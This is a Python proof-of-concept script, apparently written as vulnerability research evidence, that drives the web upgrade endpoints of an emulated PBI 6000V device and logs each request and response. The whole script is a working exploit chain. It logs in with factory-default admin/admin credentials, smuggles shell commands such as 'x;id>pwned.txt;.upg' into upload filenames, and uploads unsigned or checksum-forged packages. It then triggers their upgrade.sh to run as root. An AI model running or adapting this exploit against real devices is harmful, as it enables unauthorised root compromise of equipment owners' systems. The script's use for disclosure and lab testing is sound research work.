#!/usr/bin/env python3
"""B04-17 PoC driver: drives the PBI 6000V web upgrade endpoints of an emulated device.

usage: python3 poc.py --host 127.0.0.1 --port 8080 --pocdir <dir with *.upg> --out transcript.txt
       [--user admin --password admin]

Lab use only (isolated QEMU guest). Every request and the raw response are written to
the transcript. Steps:
  1  unauthenticated POST upgrade.do            -> must be refused (auth boundary)
  2  POST login.do with factory-default account  -> 302 to main.jsp
  3  upload with filenames  x;id>pwned.txt;.upg  and  x;id>${HOME}pbi_pwned2.txt;.upg
     -> command injection in execShellCmd("chmod 777 -R " + path); no '/' is possible in the
        filename because Spring's CommonsMultipartFile.getOriginalFilename() strips the path part
  4  upload B (no md5 entry)                    -> accepted (fail-open)
  5  upload C (attacker-computed checksum)     -> accepted
  6  upload D (wrong md5, control)              -> "MD5 checkout failure"
  7  upgrade.do for B, C, D and the boot-time registered bootpoc -> /bin/sh <path>/upgrade.sh as root for B, C, bootpoc
"""
import argparse
import http.cookiejar
import io
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ap = argparse.ArgumentParser()
ap.add_argument('--host', default='127.0.0.1')
ap.add_argument('--port', type=int, required=True)
ap.add_argument('--pocdir', required=True)
ap.add_argument('--out', required=True)
ap.add_argument('--user', default='admin')
ap.add_argument('--password', default='admin')
a = ap.parse_args()

base = 'http://%s:%d' % (a.host, a.port)
jar = http.cookiejar.CookieJar()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(jar))
log = open(a.out, 'w', encoding='utf-8')


def say(s=''):
    print(s, flush=True)
    log.write(s + '\n')
    log.flush()


def call(step, method, path, data=None, headers=None, timeout=60, note=None):
    hdr = {'Connection': 'close'}
    hdr.update(headers or {})
    req = urllib.request.Request(base + path, data=data, method=method, headers=hdr)
    say('=== STEP %s: %s %s ===' % (step, method, path.split(';jsessionid')[0]))
    if note:
        say('>>> ' + note)
    if data is not None and method == 'POST' and 'multipart' not in hdr.get('Content-Type', ''):
        say('>>> body: ' + data.decode('latin-1'))
    t0 = time.time()
    try:
        resp = opener.open(req, timeout=timeout)
        status, rh, body = resp.status, resp.getheaders(), resp.read()
    except urllib.error.HTTPError as e:
        status, rh, body = e.code, e.headers.items(), e.read()
    except Exception as e:  # connection refused / reset
        say('!!! request failed: %r' % (e,))
        say('')
        return None
    text = body.decode('utf-8', 'replace')
    say('<<< HTTP %d  (%.2f s, %d body bytes)' % (status, time.time() - t0, len(body)))
    for k, v in rh:
        if k.lower() in ('location', 'content-type', 'set-cookie'):
            say('<<< %s: %s' % (k, v))
    shown = text if len(text) <= 1200 else text[:1200] + ' ...[truncated]'
    for ln in shown.splitlines():
        say('<<< ' + ln)
    say('')
    return status, dict((k.lower(), v) for k, v in rh), body


def upload(step, filename, blob):
    b = '----b0417pocboundary'
    body = io.BytesIO()
    body.write(('--%s\r\nContent-Disposition: form-data; name="upgardeFile"; filename="%s"\r\n'
                'Content-Type: application/octet-stream\r\n\r\n' % (b, filename)).encode())
    body.write(blob)
    body.write(('\r\n--%s--\r\n' % b).encode())
    data = body.getvalue()
    return call(step, 'POST', '/uploadUpgradeFile.do?type=1', data,
                {'Content-Type': 'multipart/form-data; boundary=' + b, 'Content-Length': str(len(data))}, timeout=120,
                note='multipart part name="upgardeFile" filename="%s" (%d bytes of package data)' % (filename, len(blob)))


say('B04-17 PoC transcript  target=%s  started=%s' % (base, time.strftime('%Y-%m-%dT%H:%M:%S')))
say('factory-default credentials used: %s / %s (6000V.sql, table user_info)' % (a.user, a.password))
say('')

# 1 ---- auth boundary: the upgrade endpoint refuses an anonymous request
r = call('1', 'POST', '/upgrade.do', b'path=%2Fusr%2Flocal%2Fupgrades%2Fbootpoc',
         {'Content-Type': 'application/x-www-form-urlencoded'})

# 2 ---- login with the factory-default account (plaintext comparison in UserManagerImpl)
r = call('2', 'POST', '/login.do?loginType=0',
         urllib.parse.urlencode({'username': a.user, 'password': a.password}).encode(),
         {'Content-Type': 'application/x-www-form-urlencoded'})
logged_in = bool(r and r[0] in (301, 302) and 'main.jsp' in r[1].get('location', ''))
say('### login with %s/%s: %s' % (a.user, a.password, 'SUCCESS' if logged_in else 'FAILED'))
say('')
if not logged_in:
    say('### aborting: no session')
    sys.exit(2)
sid = [c.value for c in jar if c.name == 'JSESSIONID']
say('### session cookie JSESSIONID=%s' % (sid[0][:8] + '...' if sid else 'none'))
say('')

# 3 ---- command injection through the multipart filename
blob = open(a.pocdir + '/A_inject.upg', 'rb').read()
r = upload('3a', 'x;id>pwned.txt;.upg', blob)
blob = open(a.pocdir + '/A2_inject.upg', 'rb').read()
r = upload('3b', 'x;id>${HOME}pbi_pwned2.txt;.upg', blob)

# 4/5/6 ---- unsigned packages: no md5, forged md5, wrong md5 (control)
for step, fn, up in (('4', 'B_nomd5.upg', 'evil_nomd5.upg'), ('5', 'C_forged_md5.upg', 'evil_md5.upg'),
                     ('6', 'D_bad_md5.upg', 'evil_badmd5.upg')):
    blob = open(a.pocdir + '/' + fn, 'rb').read()
    upload(step, up, blob)

time.sleep(2)

# 7 ---- trigger: Runtime.exec(["/bin/sh", path + "/upgrade.sh"]) for each registered package
for step, p in (('7a', 'evil_nomd5'), ('7b', 'evil_md5'), ('7c', 'evil_badmd5'),
                ('7d', 'bootpoc')):
    call(step, 'POST', '/upgrade.do', ('path=/usr/local/upgrades/' + p).encode(),
         {'Content-Type': 'application/x-www-form-urlencoded'})
time.sleep(2)

# 8 ---- what the UI lists afterwards (registered upgrade packages)
call('8', 'GET', '/getSystemInfo.do')
say('### done %s' % time.strftime('%Y-%m-%dT%H:%M:%S'))
log.close()
